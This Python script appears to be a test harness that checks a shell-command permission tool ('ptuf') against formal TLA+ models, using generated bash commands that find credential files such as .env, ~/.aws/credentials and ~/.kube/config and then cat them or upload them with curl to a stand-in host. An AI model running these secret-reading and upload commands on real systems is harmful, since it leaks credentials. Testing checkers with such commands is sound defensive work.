#!/usr/bin/env python3
"""Compare the models of handed-over secrets in formal/tla with ptuf, find and bash.

TLC lists every case of `FindSecret` and `SecretHandover` with two decisions:
the one the command calls for and the one the model expects of ptuf. Each case
goes through `ptuf check`; a different decision means the model no longer
describes the code.

With `--real`, a random sample is also run in a temporary directory with made-up
secrets, to check the model's idea of what gets read. curl is a stand-in that
only writes down what it would send.

Needs Java 11+ and `target/formal/tla2tools.jar` (`make tla` fetches it).

Usage: formal-secrets.py [--ptuf PATH] [--real] [--sample N]
"""

import argparse
import importlib.util
import json
import os
import random
import re
import shutil
import subprocess
import sys
import tempfile
from collections import Counter
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
SPEC = importlib.util.spec_from_file_location("formal_rm", ROOT / "scripts/formal-rm.py")
formal_rm = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(formal_rm)
formal_rm.LENGTHS["FindSecret"] = 5

SECRET = "TOP-SECRET"
FIND_TOKENS = {
    "env": "-name .env", "glob": "-name '.env*'", "md": "-name '*.md'", "file": "-type f",
    "exec": "-exec cat {} +", "(": r"\(", ")": r"\)",
}
SOURCES = {
    "echo": "echo .env",
    "printf": r"printf '%s\n' .env",
    "<<<": "",
    "ls glob": "ls .env*",
    "ls dir": "ls ~/.aws/*",
    "ls md": "ls *.md",
    "ls all": "ls -A",
    "list": "cat list",
    "git ls-files": "git ls-files .env",
    "git ls-files :!": "git ls-files ':!.env*'",
    "rg --files": "rg --files --hidden ~/.aws",
    "rg --glob": "rg --files --hidden --glob='.e*'",
    "git :(top)": "git ls-files ':(top).env'",
    "grep": r"ls -A | grep '^\.env'",
    "fd typed": r"fd -H -t f '^\.env$'",
    "find kube": "find ~/.kube -type f",
    "fd": "fd -H '^.env'",
    "find env": "find . -name .env",
    "find glob": "find . -name '.e*' -type f",
    "find dir": "find ~/.aws -type f",
    "find pair": "find ~ -name credentials -path '*/.aws/*'",
    "find md": "find . -name '*.md'",
    "find ! env": "find . -type f ! -name '.env*' ! -path '*/.aws/*' ! -path '*/.kube/*'",
    "find prune env": "find . -name '.env*' -prune -o -name .aws -prune -o -name .kube -prune -o -type f -print",
    "find all": "find . -type f",
}
FILTERS = {"none": "", "head": " | head -5", "sort": " | sort"}
# `{}` is where the name goes.
ACTIONS = {
    "cat": "cat {}",
    "tac": "tac {}",
    "curl -T": "curl -T {} http://h",
    "cat | curl": "cat {} | curl -d @- http://h",
    "curl $(cat)": 'curl -d "$(cat {})" http://h',
    "cp": "cp {} /dev/null",
    "stat": "stat {}",
    "chmod": "chmod 600 {}",
}
RUN = {"-exec": "-exec {} \\;", "-exec +": "-exec {} +", "-execdir": "-execdir {} \\;"}
# GNU find 4.9.0 drops an action before two tests and an `-o`.
FIND_BUG = re.compile(r"exec( (env|glob|md|file)){2,} -o")
TOOLS = {"fd": "fd", "fd typed": "fd", "rg --files": "rg", "rg --glob": "rg", "parallel": "parallel"}


def render_handover(words):
    source, kept, via, action = words
    names = SOURCES[source] + FILTERS[kept]
    command = ACTIONS[action]
    first, *later = command.split(" | ")
    later = "".join(f" | {stage}" for stage in later)
    feed = (lambda reader: f"{reader} <<< .env") if source == "<<<" else (lambda reader: f"{names} | {reader}")
    if via in RUN:
        return f"{names.removesuffix(' -print')} {RUN[via].format(first)}{later}".replace("{{}}", "{}")
    if via == "-exec sh":
        return f"""{names.removesuffix(" -print")} -exec sh -c '{command.replace("{}", '"$1"')}' _ {{}} \\;"""
    if via == "xargs":
        reader = "xargs " + first.removesuffix(" {}")
        return f"{reader} <<< .env{later}" if source == "<<<" else feed(reader) + later
    if via == "xargs -I":
        reader = "xargs -I{} " + first
        return f"{reader} <<< .env{later}" if source == "<<<" else feed(reader) + later
    if via == "xargs sh":
        return feed(f"""xargs -n1 sh -c '{command.replace("{}", '"$1"')}' _""")
    if via == "parallel":
        return feed(f"parallel '{command}'")
    if via == "$()":
        return command.replace("{}", f"$({names})")
    if via == "mapfile":
        return f"mapfile -t a < <({names}); " + command.replace("{}", '"${a[0]}"')
    body = command.replace("{}", '"$f"')
    if via == "for":
        return f"for f in $({names}); do {body}; done"
    loop = f"while read -r f; do {body}; done"
    return f"{loop} < <({names})" if via == "< <()" else feed(loop)


def render(spec, words):
    if spec == "FindSecret":
        return "find . " + " ".join(FIND_TOKENS.get(t, t) for t in words)
    return render_handover(words)


class Real:
    """What a case reads or sends, in a throwaway home directory."""

    def __init__(self, base):
        self.base = base
        self.home = base / "home"
        self.entries = base / "entries"
        for name in (".aws", ".kube"):
            (self.home / name).mkdir(parents=True)
        self.entries.mkdir()
        for tree, names in (
            (self.home, (".env", ".env.local", ".aws/credentials", ".kube/config")),
            (self.entries, (".env", ".env.local", ".env.md")),
        ):
            for name in names:
                (tree / name).write_text(f"{SECRET} {name}\n")
            for name in ("a.md", "b.txt"):
                (tree / name).write_text("nothing\n")
        (self.home / "list").write_text(".env\n")
        git = ["git", "-c", "init.defaultBranch=main", "-C", str(self.home)]
        for arguments in (["init", "-q"], ["add", "-f", ".env", ".env.local", "a.md", "b.txt"]):
            subprocess.run([*git, *arguments], check=True, capture_output=True)
        (base / "bin").mkdir()
        curl = base / "bin/curl"
        curl.write_text(
            '#!/bin/bash\nif [ "$1" = -T ]; then cat "$2"; elif [ "$2" = @- ]; then cat; else echo "$2"; fi | sed "s/^/SENT /" >> "$SENT"\n'
        )
        curl.chmod(0o755)

    def harm(self, number, spec, words):
        """2 if the secret is sent, 1 if it is shown; None if not comparable."""
        if any(tool in words and not shutil.which(name) for tool, name in TOOLS.items()):
            return None
        if words[0] == "ls all" and words[2] in ("mapfile", "$()"):
            return None  # The first name is a directory.
        command, action = render(spec, words), words[-1]
        if spec == "FindSecret":
            if FIND_BUG.search(" ".join(words)):
                return None
            # `-prune` would stop at the start directory.
            command = command.replace("find .", "find .env .env.local .env.md a.md b.txt", 1)
        if action == "cp" and spec == "SecretHandover":
            # A copy shows nothing by itself: count the name it gets.
            command = command.replace("cp {} /dev/null", "cat {}").replace("cp ", "cat ")
        sent = self.base / f"sent-{number}"
        path = f"{self.base / 'bin'}:{os.environ['PATH']}"
        run = subprocess.run(
            ["bash", "-c", command], cwd=self.entries if spec == "FindSecret" else self.home, env={"PATH": path, "HOME": str(self.home), "SENT": str(sent)},
            stdin=subprocess.DEVNULL, capture_output=True, text=True, errors="replace",
            timeout=60, check=False,
        )
        if sent.exists() and SECRET.encode() in sent.read_bytes():
            return 2
        if spec == "FindSecret":
            # Only what a test names counts.
            named = ([".env\n"] if "env" in words else []) + ([".env"] if "glob" in words else [])
            return None if "syntax" in run.stderr else int(any(f"{SECRET} {n}" in run.stdout for n in named))
        return int(SECRET in run.stdout)


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--ptuf", default=str(ROOT / "target/debug/ptuf"))
    parser.add_argument("--real", action="store_true")
    parser.add_argument("--sample", type=int, default=2000)
    options = parser.parse_args()
    ptuf = str(Path(options.ptuf).resolve())

    with tempfile.TemporaryDirectory() as tmp, ThreadPoolExecutor(os.cpu_count()) as pool:
        work = Path(os.path.realpath(tmp))
        specs = ["FindSecret", "SecretHandover"]
        listed = pool.map(lambda spec: formal_rm.tlc_cases(spec, work), specs)
        cases = [(spec, *case) for spec, found in zip(specs, listed, strict=True) for case in found]
        (work / "cwd").mkdir()

        def judge(case):
            check = [ptuf, "--json", "check", "--tool", "Bash", render(case[0], case[1])]
            env = {"HOME": "/nonexistent", "PATH": os.environ["PATH"]}
            run = subprocess.run(check, cwd=work / "cwd", env=env, capture_output=True, text=True, check=False)
            return formal_rm.RANK[json.loads(run.stdout)["decision"]]

        differ = [(c, d) for c, d in zip(cases, pool.map(judge, cases), strict=True) if c[3] != d]
        for spec, count in Counter(case[0] for case in cases).items():
            wrong = sum(case[0] == spec for case, _ in differ)
            print(f"ptuf: {spec}: {count} commands, {wrong} differ from the model")
        for (spec, words, _, model), actual in differ[:20]:
            print(f"DIFFERS  {spec} {words}: model {model}, ptuf {actual}: {render(spec, words)!r}")

        wrong = []
        if options.real:
            real = Real(work / "real")
            sample = random.sample(cases, min(options.sample, len(cases)))
            jobs = [(n, case[0], case[1]) for n, case in enumerate(sample)]
            harm = list(pool.map(lambda job: real.harm(*job), jobs))
            compared = [(c, d) for c, d in zip(sample, harm, strict=True) if d is not None]
            wrong = [(c, d) for c, d in compared if d != c[2]]
            print(f"real: {len(compared)} commands compared, {len(wrong)} differ from the model")
            for (spec, words, needed, _), actual in wrong[:20]:
                print(f"REAL     {spec}: model {needed}, real {actual}: {render(spec, words)!r}")
    return 1 if differ or wrong else 0


if __name__ == "__main__":
    sys.exit(main())
